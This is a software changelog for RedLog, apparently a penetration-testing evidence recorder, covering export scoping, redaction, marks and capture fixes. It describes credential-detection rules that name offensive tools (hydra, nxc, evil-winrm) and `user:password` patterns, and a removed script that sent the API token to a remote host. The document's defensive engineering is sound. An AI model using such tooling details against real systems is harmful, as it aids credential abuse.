- **chokidar 6.** The file watcher, the PowerShell transcript follower and
  the agent transcript tailer move from chokidar 3 to 6. chokidar reads no
  patterns since 4.0, so RedLog now matches them itself, with the matcher
  chokidar 3 used: a watch path such as `/work/**/*.pdf` and an ignore
  pattern such as `**/vendor/**` mean what they meant before.
- **A very long command no longer stalls capture.** Credential detection
  reads every command line for `scheme://user:password@host`. On an unbroken
  run of letters and digits its cost grew with the square of the length: a
  64 KiB run took about 3.5 seconds on the app's main process. It now takes
  a few milliseconds. What it detects is unchanged.
- **"Scrub operator PII" also finds a path written with escaped slashes.**
  Some encoders (PHP's default) write `/` as `\/` inside JSON text. A home
  path in such text, for example in a captured response body, was left in
  the export. It is now scrubbed like the plain spelling.
- **A mark written through the API can now be masked.** `POST /api/marker`
  (which `redlog-cli mark` uses) and `POST /api/events` with a `marker` stored
  the title and note without recording where a secret was detected, so
  `sanitize` and the export had nothing to mask in them. Detection now runs
  where every event enters the record, for a mark's title, note and URL. The
  stored text is unchanged.
  - A mark written through the API by an earlier build is not rescanned: it
    keeps no detection and cannot be masked.
  - Detection is the one used for a command line: it looks at runs of 16 or
    more characters, so a short password in a note is not detected.
- **The Bookmarks page is gone; what it held becomes marks (D11).** A
  bookmark was a row outside the hash chain that could be edited and deleted
  in place. There is now one kind of note, the mark.
  - **Upgrade note:** when a project that has bookmarks is opened, each one is
    written as a mark on the chain, once. The title, note and URL are kept as
    they were, with the bookmark's id and everything it captured (browser URL
    and title, external IP, last command). The mark's "Points at" time is when
    the bookmark was made; its "Recorded at" time is when it entered the
    chain. The text is not shortened or changed, so a note that held a pasted
    secret holds it still. A secret detected in the title, note or URL is
    marked, as in any mark, so it can be masked when the mark is exported.
    What the bookmark captured (browser URL, last command) cannot be masked.
  - These marks are **not exported** until 「不匯出」 is switched off for
    them, and an amendment of one stays behind with it. A mark cannot be
    deleted: correct it with an amendment. Pinning is gone.
  - Removed with the page: the Evidence header's Bookmarks tab, `GET` and
    `POST /api/bookmarks` (they answer 404), `redlog-cli bookmark`, the
    `retention.bookmarks` setting and its cleanup, and the plugin capability
    `read:bookmarks` (a manifest that lists it is refused as an unknown
    capability). A `config.yaml` that still has `retention.bookmarks` loads.
    With a keep-days above 0, bookmarks that would have aged out now stay as
    marks.
  - To note an endpoint to come back to, write a mark: the form offers the
    browser tab's URL when its options are open, and `redlog-cli mark` or
    `POST /api/marker` take it in the title or notes.

- **Exports and the local API now hand out only what is decided to leave
  (Spec 077).** One decision covers every exit: the export dialog's json,
  ndjson, timeline, HAR and bundle, and `GET /api/events`, the search, HTTP
  bodies, terminal replay and the two API exports. A row leaves when its
  target is in the project's scope or the operator answered 交付 for it. It
  stays behind when it is out of scope, marked 不匯出, or not yet answered.
  Operator markers and RedLog's own `system` rows leave whatever the scope,
  apart from the few that are about a host or about another row.
  - **Upgrade note:** a project with no scope exports none of its captured
    rows until they are answered. The same holds for rows recorded before
    2026-11-15, which carry no target stamp, and for commands with no host.
    The export dialog asks about them in groups (answer 交付 or 不交付),
    and an answer is a row on the chain.
  - Out-of-scope rows are no longer masked. They stay behind unless
    「這次包含」 is ticked for that export, and then they leave unmasked.
  - The dialog's inclusion section shows 範圍內, 交付, 範圍外, 待確認,
    已排除, 已清除 and 分類改變. The mask toggle and the old rows are gone.
    The completion screen says how many rows stayed behind and why.
  - Every file carries the delivery's counts. Each app export, and each
    `/api/export/har` and `/api/export/bundle` call, leaves an
    `export_sealed` row on the chain with the delivery record. API reads
    answer with `excluded` and `delivery`, and a withheld HTTP body answers
    404, as a missing one does.
  - The inspector's 不匯出 toggle writes a delivery mark on the chain. The
    first time this build opens a project, the marks an older build kept in
    its `do_not_export` table are written to the chain the same way, and the
    table is dropped (rulings 28 and 31, 2026-12-04 and 2026-12-05).

- The output of an interactive session recorded by `redlog-session` (for
  example `ssh host`) is now filed under the host the session was opened
  against. The session's start event already carried that target, read from
  its command; the output and the end carried none. From now on they take
  the target their session's start was stored with (`target_via: command`).
  Events already recorded are unchanged. A session whose command names no
  host is unchanged, and so is the built-in terminal. A jump host
  (`ssh -J`) is still read as before (ruling 20, 2026-12-04).
- `GET /api/scope` no longer returns `violations`, the list of out-of-scope
  observations with the host and the first 200 characters of the command of
  each. The response is `{ configured, targets, violationCount }`. The list
  was returned whatever had been decided about the events it came from, so
  the host and the command of an event marked do-not-export could still be
  read through this route (ruling 19, 2026-12-04). The Scope screen is
  unchanged: it reads the project database. `violationCount` is counted as
  before: since the app started or the project was switched, stopping at
  500.
- Marking a command do-not-export now keeps the whole command out of every
  export. A finished command is two events, its start and its end, and both
  carry the command line. The Timeline marked the end only, so the command
  line still left in the start event; a command marked while it ran had the
  same hole the other way round once it finished. A mark on either event now
  leaves both out (ruling 9, 2026-12-03). The command's captured output goes
  with them, including what a still-running command has already printed:
  until now that output was held back only after the command ended. The
  switch follows the command: it reads "Excluded from export" on either
  event, and pressing it clears the mark from both. HTTP exchanges are
  unchanged: a mark on a request or a response still covers that one event.
- `GET /api/export/har` no longer carries the events marked do-not-export,
  and `GET /api/http-body/<sha>` answers 404 for a body that only such events
  reference. The export dialog and `POST /api/export/bundle` already left them
  out; these two routes did not. The read routes (`GET /api/events`,
  `GET /api/events/search`) and `POST /api/terminal/replay` are unchanged and
  still return marked events.
- An evidence bundle no longer carries the files of the events marked
  do-not-export. A terminal recording that holds such a command is left out
  whole: the preview lists it as "holds N event(s) excluded from export", it
  cannot be ticked back in, and the manifest names it in `omittedAttachments`
  with the reason `contains-withheld`. To send that recording, remove the mark
  from the event first. A screenshot whose own event is marked is not listed
  or copied, and an HTTP body no delivered event references is not copied,
  whether or not scope masking is on. A command on a personal domain (loopback
  by default) is unchanged: its row is left out and its recording still
  travels (rulings 1, 3 and 8, 2026-12-03).
- A new mark carries a title and notes only, on every way of making one: the
  main window, the HUD, `POST /api/marker` and `redlog-cli mark`. The last two
  now refuse `severity` and `category` (400, and exit 1 for `--severity` and
  `--category`). Marks already written keep their severity and category,
  read as before, and a mark with neither reads as its title alone. A mark's
  severity can no longer be amended; amendments that changed it are still
  folded and listed. The transcript's pick buttons, "picked only" and
  multi-step "copy as Markdown" are removed; copying one step stays
  (rulings 4 and 5, 2026-11-12; severity amendment, 2026-12-01).
- Timed screenshots and the screenshot taken when a command ends are removed
  (ruling 7, 2026-11-12). A project that had an interval set stops producing
  frames after the upgrade; its `screenshot.intervalSec`, `diffThreshold` and
  `captureOnCommand` stay in `config.yaml`, unread. Screenshots already
  recorded are unaffected, and screenshots taken from the shortcut, a marker
  or `POST /api/screenshot` work as before (#819).
- The update check at launch is removed: updates are checked only when "Check
  for updates" is pressed in About. The launch-check switch is gone with it
  (#819).
- Air-gap (`network.offline`) switched on while a project is open now stops
  the NTP queries and the update check at once; before, both kept going until
  the project was reopened. Switched off again, NTP and anchoring resume as
  they do at open.
- A `~/.bashrc` that still holds the block the bash install wrote before
  2026-09-22 made every new shell print "No such file or directory" and record
  nothing, and nothing in the app could see the line. Settings ▸ Commands &
  terminal now names the file and line on the Bash row and removes the block
  on request; installing or removing the bash hook takes it out as well. Only
  a line under RedLog's own marker comment is touched, and the old file is not
  loaded or migrated (#879).
- After an upgrade that changes the search index's format, the first search
  no longer stops the app while every saved body is read again (35.7 s on a
  3,183-body project). The index is rebuilt in the background from the moment
  the project opens, in short slices; commands and traffic keep being
  recorded, and a search made meanwhile answers from what is indexed so far
  and says how many saved items are done. One saved body is still indexed in
  one piece, so a single very large one can hold the app for as long as it
  takes to read (#881).
- A short `-p` is recorded as a credential only for the programs where it is
  a password (mysql, sshpass, hydra, nxc, evil-winrm and others). `mkdir -p`,
  `docker run -p 8080:80`, `sqlmap -p id` and `curl -p` no longer leave a
  false `credential_use` row. `curl -u user:password` is now recorded, and so
  is a GitHub, GitLab, Slack, npm, Hugging Face or AWS token written on the
  command line. The stored command keeps its text, and gains a redaction span
  over each secret found, which `POST /api/sanitize` applies when asked for
  the `command` field. No screen masks a command yet (#866).
- A scope entry typed with a port (`10.0.0.5:8443`) is still not added, and
  the message now says why: an entry covers every port on its host (#868).
- On the Targets page a target that matches an exclusion rule reads "Excluded"
  (已排除), the word the scope tester already uses; "Out of scope" is left for
  a target no rule lists (#868).
- Settings ▸ General ends with an "At startup" group that says what RedLog
  does unasked when it starts: it asks the login shell for its PATH once
  (macOS and Linux), and it registers two global shortcuts, for a mark and for
  a screenshot (#867).
- The target being worked on can be cleared: on the Targets page its "Working
  on this target" badge is now a "Stop working on this" button. Until now the
  selection could only be moved to another target, so every later mark,
  screenshot and added file kept being recorded against one. The mark row
  shows that target while the mark cites no event; a mark that cites an event
  takes that event's target, and the row then names none (#870).
- Opening a project no longer starts `mitmdump`. Until now a project open
  started RedLog's HTTP capture proxy once whenever `mitmdump` was on PATH,
  which also created the mitmproxy CA under `~/.mitmproxy` on a machine that
  had none. HTTP capture now starts when you start it: "Start HTTP capture" in
  Settings ▸ Browser or on the capture setup card, or launching the capture
  browser. A project opened without doing either records no HTTP, and Capture
  Health says the proxy is not started (#867).
- Each count on the Evidence page leads to where those rows are. The line was
  one button, "Files · Screens · Recording", that opened the Screens view,
  which lists screenshots only: a file you had just added was not there, and
  marks were not counted at all. Now Files and Markers each open the activity
  log with that source chosen and the search box emptied, Screens opens the
  Screens view, and Recording is a number with no link, because there is no
  list of recordings to open (#866).
- An amendment to a mark now goes with the mark it amends when something is
  exported or read through the API. A mark you had answered 「不納入交付」 for
  stayed behind, but amending it afterwards wrote a new row that was handed
  out, title and notes included: marks are delivered whatever their target,
  and the exclusion named only the original row. An amendment is now withheld
  whenever its mark is, and asked about when its mark cannot be found
  (Spec 077 S45).

- **Candidates are pre-releases.** A tag with a suffix (`v0.20.0-rc.1`) is
  published as a GitHub pre-release, so the "latest" release that the README
  links to and the in-app update check reads stays on the last full release.
  The update check also orders versions correctly around a candidate: 0.20.0
  is newer than 0.20.0-rc.1. It used to read the suffix as two more numbers
  and answer that it was not. The same reading called an update to 0.20.0
  completed while 0.20.0-rc.1 was still running. On Windows a machine on a
  candidate is offered the next full release, as on macOS and Linux. (A later
  candidate is offered too, from the candidate after rc.2: see above.)
- **Settings say what HTTP capture does not see.** Browser & HTTP capture
  ends with one line that opens onto four cases with no HTTP record: a client
  outside the proxy, an untrusted or pinned certificate, HTTP/3, DNS. The
  connection monitor warning now gives its poll interval. README and the user
  guide carry the same list.
- **Browser background traffic.** The HTTP page says how much of what it
  shows looks like a browser's own background traffic, and offers the hosts
  to hide. The list opens with nothing ticked and has a select-all.
- **A command that hits an excluded target says so** at the next prompt of
  the terminal that ran it.
- **Bash keeps recording when `PROMPT_COMMAND` is replaced** outside a
  prompt.
- **A session a command opened is withheld with that command** in an export
  that leaves the command out.
- **The AI source menu lists the sources that have a session in the
  project.**
- **The dashboard's issues panel uses the status bar's two words and
  counts**: "Needs attention" and "Pending".
- **The Commands row no longer says "Hook not installed" beside "Running".**
- **curl's `-u` with the value attached** (`-uuser:pass`) is read as a
  credential, like the spaced form.
- **Every API request that reads a JSON body rechecks the project** after
  the read, and answers `409` when it changed or closed meanwhile. Three
  routes did not.
- **Windows reads its DNS resolvers in-process**, without starting
  PowerShell every 30 seconds.
- **The HUD's exposed alarm is driven by a timer**, not a CSS animation.

## v0.19.0 — 2026-11-17

Release. Everything merged since v0.18.6 (#490–#804). The full Chinese notes
are in `docs/RELEASE-v0.19.0.md`; the main lines are:

- Interface rebuilt on the final Stitch designs (Spec 069): project picker,
  dashboard, activity log and Reader, timeline (standard / swim-lane modes,
  toolbar, density waveform with a draggable focus window, card rail, bottom
  detail bar, click to select and double-click to open), evidence, terminal,
  targets and scope, single-column settings and plugin management, sidebar.
  Claims the data cannot support were replaced rather than copied (#579–#654,
  #768–#774, #785).
- Search and reading: recordings and AI transcripts are searched by default, a
  multi-word search matches across one exchange, "events around this one", a
  loot hit read in place, and the Reader says what happened to a command's
  output (#682, #705, #718, #784, #788, #790).
- Export and evidence: bundles are sealed and their attachments checked
  against the chain (bundle v4; an older verifier rejects a v4 bundle, the new
  one still verifies v3), scope masking covers params, headers, cookies, URL
  queries and derived rows, the whole project is the default, and the heavy
  work runs in the export worker (#683, #711, #775, #778, #783).
- Capture and provenance: every new row records how it arrived and how it got
  its target; same-millisecond events keep their recorded order; the shell
  hooks install where the shell reads and print nothing at shell init (#708,
  #717, #765, #773, #795–#803).
- Durability and safety: the project writer runs `synchronous=FULL`, an
  unreadable `config.yaml` stops the open instead of being replaced by
  defaults, saves are atomic, and an exported profile carries only the scope
  (an old-shape profile with `network:` is refused) (#721, #725, #751).
- Platform: Electron 45, xterm 6 (#675, #714).

- Removed `redlog-share-worker/`. Nothing in the app called it, and the
  Settings ▸ Cloud share page the README pointed to no longer exists.
- Removed the bundled `transparent-proxy` plugin, which rewrote this host's
  nat rules as root. HTTP capture runs alongside the operator's own proxy. The
  mitmproxy addon no longer stamps `proxy_mode` on HTTP events. If a redirect
  is still up, run the plugin's `transparent-proxy.sh down <port>` as root
  before upgrading; the script that removes the nat rules goes with the plugin.
- Removed clipboard monitoring: the Host monitors pack is process, connection
  and file monitoring, and the timeline has no clipboard lane. Rows a project
  already holds open in the system lane with the generic reader. A
  `clipboard` section or `packMembers.clipboard` left in a project's config is
  ignored, and the external API no longer accepts `agent_type: clipboard`.
- With only an Exposed IP list set, an address that is not on it is now shown
  as unknown instead of safe in the status bar, the IP card, the HUD and the
  timeline. Nothing matched a Safe IP list, so nothing says it is safe. Exposed
  addresses are unchanged, and stored `presumed_safe` events keep their value.
- Removed `hooks/vps-deploy.sh`. It was already disabled, but it still shipped
  in every package with the steps that copied the API token, which can read
  every event, export, sanitise and switch recording, to a remote host. Remote
  capture is not supported until append-only credentials exist (Spec 071). The
  package check now refuses the file, and a source scan fails if a shipped
  script, UI string or doc again copies the token to another host.
- IP status: SAFE now needs an address that was read and is still being read.
  A status with no address, a failed lookup, an address not re-read within
  (confirmations + 1) polls plus 30 s (a pool that never confirms a new
  address used to keep the old one SAFE indefinitely), or a verdict from the
  previous project's lists reads as unknown. The status bar, the dashboard card
  and the HUD take this from one function (`core/alert/ip-safety.ts`).
- Settings ▸ Capture sources: the native/PTY command lists are replaced by one
  card per tool profile (shipped or a plugin's). Each card keeps four things
  apart: where the profile comes from; whether each environment (the app, and
  each shell's first-prompt report, with the time) found the executable, where a
  miss reads "Not found on PATH" and changes no mode; the effective mode and the
  source it came from (your override, a profile, a shipped default, or no rule),
  with a conflict shown with the profile that kept the command and an unusable
  profile named instead of skipped silently; and, as separate lines, how that mode
  is captured and its limits (a PTY command runs native in bash, with
  `capture_reason: no-pty-wrapper`). The card has no Start, Stop or override
  control. Settings runs one PATH lookup when the page opens, and Rescan runs
  another on request (Refs #499).
- Shell senders (`shell-common.sh`, `redlog-send.sh`, `redlog-agent.sh`) no
  longer put the API token in a process's argument list, where a process
  listing shows it to other users on a shared host. `redlog-send.sh` and
  `redlog-agent.sh` also send their payload on stdin instead of as an argument
  (Refs #489).
- Capture Health: the status bar dot and the dashboard card no longer keep the
  last verdict on screen after a failed read. They say "last confirmed … ;
  current state unknown" with the time, and a failed read neither raises nor
  clears the capture issue. One shared snapshot now feeds the status bar,
  dashboard and both capture settings pages (Refs #298).
- HTTP capture: the proxy addon no longer reads a spool record the app's drain
  removed mid-write as a full spool, so a capture gap is not lost to that race.
  Every gap it still cannot save leaves one log line carrying its reason, window
  and project, which the app records as `gap-unsaved` with that window (before,
  only a full send queue was read, and a failed delivery-unconfirmed write left
  nothing). An event answered after the project closed on quit is a
  `proxy-stopped` gap, not a `project-switched` one (Refs #507, Refs #291).
- Windows: the AI capture sidecar directory (`agent-transcripts/`) is restricted
  to the current user, as the keys directory is. When that cannot be applied,
  the session is not captured and the source reports a capture error (Refs #489).
- Plugins: a plugin with a capture entry that RedLog installs (`shell-source`
  or `claude-settings`) now waits in Settings ▸ Plugins for your approval, at
  its current content, like terminal profiles do; its install is not offered
  until then, and a changed hook file asks again. A capture's `installMethod`
  must be one of those two or `manual`, `installTarget` a bare `.sh`, `.zsh` or
  `.bash` file name written inside `~/.redlog`, and `shellRcFile` one of
  `.zshrc`, `.bashrc`, `.bash_profile`, `.profile`; a plugin that says otherwise
  fails to load with the field named. A plugin can no longer declare a redaction
  `allowlist` (a manifest that does fails to load); plugins can only add to what
  is masked. A plugin's `commandTags` and `targetExtractors` patterns run under
  the 250 ms time limit loot patterns have, and an extractor's `param` is a
  flag name, matched literally (Refs #499).

- Settings ▸ Plugins: the page now lists every plugin with a search box and a
  "Needs attention" filter, and full diagnosis moved to a detail panel. The
  list keeps one line per anomaly; the detail reads five axes — trust, install,
  project, health and what took effect — so a loaded plugin is never shown in a
  single "OK" colour. "No contributions reported yet" is stated as such, never
  as all-accepted. One column at every width: opening a plugin replaces the
  list with its detail, and a back entry returns to the list (Spec 065; single
  column since Spec 069 T019).

## v0.18.6 — 2026-11-01

Release. Supersedes v0.18.3 as the current download; carries everything in
the v0.18.4 and v0.18.5 prereleases.

- PowerShell: a failed cmdlet after a native command no longer reports that
  command's exit code (#477).
- WSL: the hooks give `cmd.exe` no stdin, so a script piped into an
  interactive bash is no longer swallowed while the hook loads. Under NAT
  networking the API is not reachable from WSL and events arrive through the
  spool replay (#478).
- WebSocket and raw TCP streams no longer grow mitmdump's memory without
  bound; the addon keeps only the newest message (#479).
- A body cut at the capture cap keeps its known total: "saved 10.0 MB of
  16.0 MB", or "total unknown" (#480).
- A raw TCP stream records its close (`tcp_end`): `ended` or `interrupted`,
  judged against its saved messages (#481).
- A terminal recording recovered after a crash lists the parts on disk with
  their hashes, and its open commands get a `recovered-orphan` boundary; both
  read as interrupted (#482).
- The export preview counts recordings and commands a crash cut off, and an
  ended terminal tab says what its recording went through (#483).
- A shell `command_end` no longer re-reads the pivot list unless a pivot is
  open (#485), and a closed tunnel stays closed however many commands follow
  it (#486).
- The installer leaves out MSBuild's intermediate files, which made an upgrade
  fail from an install folder deeper than about 120 characters (#476).
- Packaged smoke, real installs and long-stream and PTY soak results are
  recorded in `docs/PACKAGED-SMOKE.md` and `specs/063-long-recording-segments/`
  (#474, #475, #484).

## v0.18.5 — 2026-10-31

Prerelease for closed internal testing.

- The capture browser trusts the managed proxy's CA by its key
  (`--ignore-certificate-errors-spki-list`) in RedLog's own profile, so HTTPS
  works through it without a root certificate in any trust store (#458).
- HTTP events that arrive after a project switch stay with the flow's own
  project: late answers, the TTL sweep's `http_request_dropped`, cookie
  rotations and DNS answers. A refusal at the switch leaves the old project a
  `project-switched` gap (#462, #465).
- A refusal at a full proxy queue leaves a `queue-full` gap with an exact
  count. A gap that could not be saved shows on the Capture Health card and
  the Timeline. A gap entirely inside a pause is dropped (#462, #463).
- A streamed flow's detail says whether its end was observed and every
  segment saved, which segments were not, or that no end was recorded at all
  (`completion-unknown`) — a forced kill no longer reads as complete (#469).
- HAR export keeps stream-only flows in `log._redlog.partialFlows`, counts them
  in the preview, and fails when a sidecar changed after the preview (#462,
  #463).
- The open database refuses a row for another engagement. Work that outlives
  its project — anchoring and anchor upgrades, the anchor and NTP loops'
  first ticks, screenshots, the CDP poll, bookmarks, `/api/marker`,
  `/api/bookmarks`, `/api/sanitize` and scope recompute — no longer writes
  into the next one (#466, #467, #471).
- The capture browser closes with the project that launched it, since its
  profile is that project's; the leave and switch confirmation says so
  (#471).
- Git Bash delivers directly instead of through the spool, and WSL finds the
  Windows app when `appendWindowsPath=false` (#468).
- A refused export names the check that refused it (`check`) (#468).
- Search: a filter flipped within 0.3 s of typing is no longer overwritten by
  the keystroke's pending search (#467).
- One managed-capture start runs at a time, and a start waits for the
  previous proxy to release its port (#464).

## v0.18.4 — 2026-10-28

Prerelease for internal testing.

- Uninstalling on Windows takes RedLog's lines back out of the PowerShell
  profiles and of every WSL distro's rc, even when `~/.redlog` was already
  cleared. Upgrades keep them. Project data is still kept.
- The tray menu follows the app's language, and the quit confirmation shows
  plain buttons on Windows.
- A WSL rc line that points at another build (moved install, dev checkout) is
  no longer reported as installed, and install replaces it. The WSL scripts
  run with `wsl.exe -e`, so the distro's own shell no longer swallows their
  arguments.
- A leftover `~/.redlog` in a WSL distro is adopted only while its own token is
  accepted. The resolver probes `/api/whoami` instead of `/api/health`, which
  answers for any caller; under mirrored networking that port is the Windows
  app, so a stale token sent every event to a spool nothing drains. A 503 (app
  up, no project open) still keeps the native directory, because the token
  cannot be judged then (#326).
- The hook sends event bodies on stdin, so a native Windows curl never has to
  resolve an MSYS path when `MSYS_NO_PATHCONV=1` is set. Such commands used to
  reach the record about 30s late, through the spool (#345).
- The main window shows itself once its page has loaded, even when the GPU
  never paints a hidden window. Before, every launch not restored maximized
  stayed hidden on such hosts.
- At launch, an enrolled shell's hook copy under `~/.redlog` is rewritten when
  it differs from the bundled hook, so an upgrade no longer leaves the shell on
  the old hook while Settings says installed.
- PowerShell commands pair their start and end, so one command is one row.
- Windows wording: the HUD, its settings and settings search name the tray and
  Ctrl+Shift+P instead of the macOS menu bar and ⌘⇧P.

- Search includes verified saved text attachments and confirmed AI JSONL
  prefixes, with source coverage and filter restrictions. Recording hits bind
  complete frames to a source version and physical byte range; rewritten or
  missing sources lose stale hits. Text-query paging keeps a fixed dataset and
  coverage revision. Binary content and unconfirmed tails remain outside text search.

- Saved-content readers distinguish copying the current window from copying
  the saved version (up to 1 MiB). Larger or binary content can be saved through
  the native file dialog in bounded chunks, with source/project checks,
  existing-file protection and cleanup on failed delivery. This retrieves a
  local source field; it does not apply evidence-bundle export policies.

- I/O and AI reading modes can select a stored source Session, with separate
  Claude Code/Codex selection. Session reading and export share a fixed dataset;
  new arrivals require explicit refresh. The catalog is paged and ordered by
  recent activity, with project/provider/capture namespaces kept separate.
- Saved-content readers expand without losing Find or position. Selected text
  can be saved as an evidence marker with its source version, UTF-8 byte range
  and digest. Reopening verifies the original; missing or changed evidence is
  reported rather than reattached. Binary and transformed coordinates are not
  guessed.
- Primary navigation now groups five workspaces plus the optional terminal.
  Targets/Scope and Screenshots/Loot/Bookmarks retain their existing pages as
  workspace tabs. Original-event Timeline and continuous Transcript remain
  available through evidence links and the command palette pending full parity.
  Returning from another workspace preserves the Activity query, reading mode,
  Session and visited readers within the same project.

- The Activity workspace shares one project search across Operations, Input /
  Output, AI Conversations and Raw Events. Empty queries browse the record;
  source output, recording-index search and operation/session export remain
  available. Visited readers retain their position and content Find state.
  Hidden readers defer live refresh, and export selection follows the active
  reader. Existing Timeline and Transcript navigation remains until parity.
- Settings groups existing pages into Capture Sources, Project & Scope,
  Data & Privacy, Interface & Controls, and Advanced & System without changing
  project permissions or save ownership.

- Selected operations and source sessions can be exported through the shared
  export dialog as JSON, NDJSON or evidence bundles. Selection stays within the
  reviewed dataset and source namespace. Related recordings require explicit
  selection, preserve approved prefixes, and never add newly written parts.
  Bundle copying is restricted to approved attachments and checked afterwards.
- Saved UTF-8 output and HTTP bodies larger than 16 MiB now use bounded chunks
  in the global full-text index, including tail matches and terms in different
  chunks of the same source. Source changes invalidate obsolete matches.

- Export attachment selection restores keyboard focus before the updated preview
  is painted, after its controls are enabled.

- HTTP verification now changes its nonce and readiness together with the proxy
  endpoint and certificate policy. Initial loading can no longer expose a stale
  check that discards a reply or clears a just-started timeout.

- Added the Activity query contract: stable operation IDs, database grouping
  before pagination, frozen dataset boundaries, bounded source-event pages and
  separate match/context counts. Project changes and retention invalidate stale
  references explicitly. Known Claude Code/Codex tool schemas distinguish
  execution, file operations, search and browsing; unknown tools stay unknown.
  Search now offers Operations and Raw events using the same query/filter.
  Operation details open matching source Events first and read saved Shell,
  AI and HTTP text in bounded windows. Content Find scans the saved version;
  returning from the original Event preserves search and reading position.
  The existing main navigation remains until reader/search parity is complete.
- Body search now handles decoded UTF-8 sidecars, retries files that arrive
  later, removes missing-file hits and rejects replaced contents. Search
  reports missing, binary, unavailable and over-budget content. The per-body
  FTS budget is 16 MiB; larger originals remain saved and available to the
  bounded content reader and its Find operation.

- Terminal App restrictions on macOS now check OS-observed process ancestry and
  bundle identity instead of trusting TERM_PROGRAM, WT_SESSION or a built-in
  terminal flag. Unknown origins are excluded. Unsupported platforms do not
  offer a restriction they cannot enforce; existing unsupported choices can be
  reset to all terminals.
- An offline local receiver no longer makes the foreground stream discard the
  bounded output record that the shell can preserve for replay. Paused or
  refused streams do not use this offline fallback.
- Command and AI Tool pairing now keeps repeated commands, other providers,
  source Sessions and capture namespaces separate. Conflicting records remain
  unpaired instead of silently selecting the last copy. POSIX adapters include
  their source Session identity; stored evidence is not rewritten.

- Optional AI capture now ships only Claude Code and Codex, both uninstalled
  by default. Removed the OpenCode parser package, source controls and executable
  plugin example. Removed-provider settings cannot authorize capture; already
  recorded evidence remains readable and exportable.

- AI conversation acceptance now runs Claude Code first, then Codex through the
  same optional install, directory authorization, message/tool I/O, search,
  transcript, JSON delivery and removal journey. Fixed multiline text search:
  JSON newline escapes no longer turn the next word into a different token.
  Collapsed tool calls now show their input rather than only an opening brace.
  Rebuilds only derived search indexes; evidence bytes and hashes stay intact.

- Project identity, operator and profile handoff now live under Project & scope;
  appearance contains only display preferences, without adding settings pages.
  Source/evidence settings use their pane width. Ordinary actions share wrapping,
  density-aware buttons; narrow title bars reflow rather than losing actions.
  Long recording-status labels shrink while uptime and HUD remain reachable.
  Dashboard loading follows the current vertical layout.

- Repeated JSON, NDJSON, HAR and Timeline exports in the same second now keep
  separate files and manifests instead of overwriting earlier deliveries.
  Removed seven redundant source-expression tests and updated layout checks
  and platform prerequisites to match the current UI and installers.

- Non-modal notifications no longer cover dialog actions in compact windows.
  Export failure/retry and missing approved-attachment recovery are exercised
  with real isolated filesystem failures; errors retain their existing lifetime.

- First-run work actions stay above source setup. Recent evidence sits with
  terminal capture beside pending web setup, without the enclosing duplicate
  card. Start work replaces the duplicate Later action once command proof
  exists. Operator guides now describe Bash auto-output and current source
  settings; installed-smoke checks follow the actual daily settings route.

- Reduce ordinary Zsh command overhead by deferring relay imports used only for
  HTTP delivery, explicit execution and diagnostics. HTTP flow pages sort only
  selection metadata before loading complete evidence, avoiding large inline
  bodies in the ranking step. Capture limits, full bodies and export selection
  semantics are unchanged. Local synthetic benchmarks are recorded in Spec 062.

- Shell startup announces only that the hook loaded. Terminal status distinguishes
  an enabled switch from missing project/operator identity; start reports its
  resulting state and no longer emits a resume after a refused project switch.
  With no project, the offline warning no longer promises spool replay.

- Evidence bundles preserve the approved terminal-recording bytes, including
  operator paths and identifiers, instead of silently applying partial PII
  replacement while advertising no PII scrubbing. Whole-recording exclusion
  and snapshot boundaries remain in effect. Empty HTTP fields no longer appear
  as active conditions in export summaries.

- First-run recording setup uses the available width: terminal and HTTP(S)
  setup sit side by side when space permits and stack in narrow windows.
  The expanded built-in terminal no longer inherits the old form-width cap.

- Export previews label total attachments correctly, show recording warnings
  only when casts are included, and keep JSON free of attachment-selection
  instructions. Filter summaries use readable boolean states; narrow summary
  labels stay readable beside long conditions. Export selection is unchanged.

- Keep HTTPS verification distinct from a listening proxy across page changes;
  retain only this process/CA's verified client and clear proof on restart.
  Core health links open the matching settings, which can reopen HTTPS checks.
  First-run prioritizes external shells and shows browser-path choices before
  setup steps. CA search resolves its real field instead of interpolation
  templates or foreign WSL states. Manual capture sources declare platforms;
  foreign setup stays out of the main list while live producers remain visible.

- HTTP history's All button clears method, status and host choices and reports
  its selected state consistently. URL text and shared filters remain independent.

- HTTP request/response tabs now share the full body reader, including inline
  content, sidecars and truncation, instead of showing only the paired preview.
  Failed paired reads offer retry. Long bookmark titles/actions and unbroken
  notes wrap within the pane; sticky HTTP controls no longer show content through.

- Complete the layout follow-up: a single bookmark empty state and full-width
  creation form, page-scrolling integrity anchors, compact numeric settings,
  responsive AI/VPN lists and HUD size stops that align and advance by keyboard.
  Scope and empty HTTP views link to their settings; command search shows exit
  results, and failed HTTP reads no longer claim a complete empty record.

- Built-in capture settings use responsive source cards instead of capped,
  stretched single-column rows. The current terminal recording mode stays
  visible; tool classifications and CLI details expand on demand. Transcript
  search keeps a usable width and wraps instead of shrinking to a few letters.

- Manual walk of all 11 views and all 12 settings pages with seeded data,
  judged page by page instead of by scan. Two restatements found and removed:
  the event-log band header repeated the view title (攻擊時間軸 twice on one
  screen — the header keeps only what it uniquely has: the hidden count and
  the row count), and the screenshots banner repeated the title's count
  (截圖 (2) / 已載入 2 張截圖 — the title's `2+` already marks a partial
  list, so the banner carried nothing in either state). Everything else went
  back: each settings hint states a consequence or the fix path, the
  bookmarks empty state carries the bookmark-vs-marker distinction (which is
  a chain-of-custody fact, not decoration), and the completeness chips on
  HTTP/transcript/loot stay because only they say whether older data exists.
- The status-bar scope chip is now clickable, like its fault-counter
  neighbours. 「範圍 未設定」was a `<div>` the operator could read but not act
  on: no route from the warning to the lists that fix it. It now opens
  設定 ▸ 範圍規則 — every state, same destination.
- Redundancy audit: the first-run ordering switch `engagement.focus` was
  removed from the config type by commit 7de4b9b6 together with its UI and
  reads, but the field and its comment stayed behind unread. Deleted. The HUD
  scale slider showed its value twice — a right-hand label and the highlighted
  tick under the thumb — the right-hand label is gone; the tick and
  `aria-valuetext` remain. Everything else checked and kept: no dead i18n keys
  (dynamic prefixes count), every config leaf is read, the 8 allowlisted
  exports carry recorded decisions, and the 36 English label collisions are
  real per-context keys (zh-TW renders almost all of them differently).
- The first-run entry button follows the shell actually picked. 「記我的 Zsh
  終端」named the detected shell, but the picker inside the flow can install a
  different one, and after choosing Bash the button still advertised Zsh — the
  one text left contradicting what the flow was doing. The selection now
  replies up and the label follows it.
- Density now changes what it says it changes. `--pad`, `--gap` and
  `--section-gap` were declared and read by nothing, so switching to tight
  shrank only the sidebar rows while the comment in `density.ts` claimed the
  padding moved too. The three variables are bound to `p-pad` / `gap-gap` /
